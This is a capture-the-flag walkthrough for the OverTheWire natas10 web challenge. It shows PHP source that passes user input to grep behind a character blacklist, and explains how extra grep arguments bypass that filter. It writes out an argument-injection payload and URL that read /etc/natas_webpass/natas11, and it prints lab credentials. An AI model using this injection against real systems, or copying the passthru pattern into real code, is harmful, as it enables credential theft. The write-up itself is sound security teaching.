INSTRUCTION:

http://natas10.natas.labs.overthewire.org
username: natas10   password: nOpp1igQAkUzaI1GUUjzn1bFVj7xCNzu
Same word-search box as natas9, but now it says "For security reasons, we now filter certain characters". Goal: natas11 password.

SOLUTION:

source shows they added a filter before the grep:
  if(preg_match('/[;|&]/',$key)) { print "Input contains an illegal character!"; }
  else { passthru("grep -i $key dictionary.txt"); }

so ; | & are blocked, which kills my natas9 trick of chaining a second command. but they left grep itself wide open, and grep is happy to read MORE files than just dictionary.txt. i dont need a second command at all, i just feed grep extra arguments.

if i set:
  key = .* /etc/natas_webpass/natas11
the command becomes:
  grep -i .* /etc/natas_webpass/natas11 dictionary.txt
now grep searches the regex .* (matches every line) across BOTH files, and because there are multiple files it prints the filename in front of each match. so the natas11 password file gets dumped:

http://natas10.natas.labs.overthewire.org/?needle=.*+/etc/natas_webpass/natas11&submit=Search

output line:
/etc/natas_webpass/natas11:U82q5TCMMQ9xuFoI3dYX61s7OZD9JKoK

password for natas11:
U82q5TCMMQ9xuFoI3dYX61s7OZD9JKoK

KNOWLEDGE:

blacklisting a few characters is a weak fix, it only blocks the exact tricks you thought of. here they stopped command CHAINING (;|&) but the underlying program (grep) is itself an arbitrary-file-reading primitive: give it a regex that matches everything (.*) plus a filename and it leaks that file. lesson: dont blacklist, and dont pass user input as arguments to powerful tools. think about what the "intended" command can already do with extra/hostile arguments (this idea, abusing a normal binary, is the whole spirit of GTFOBins).
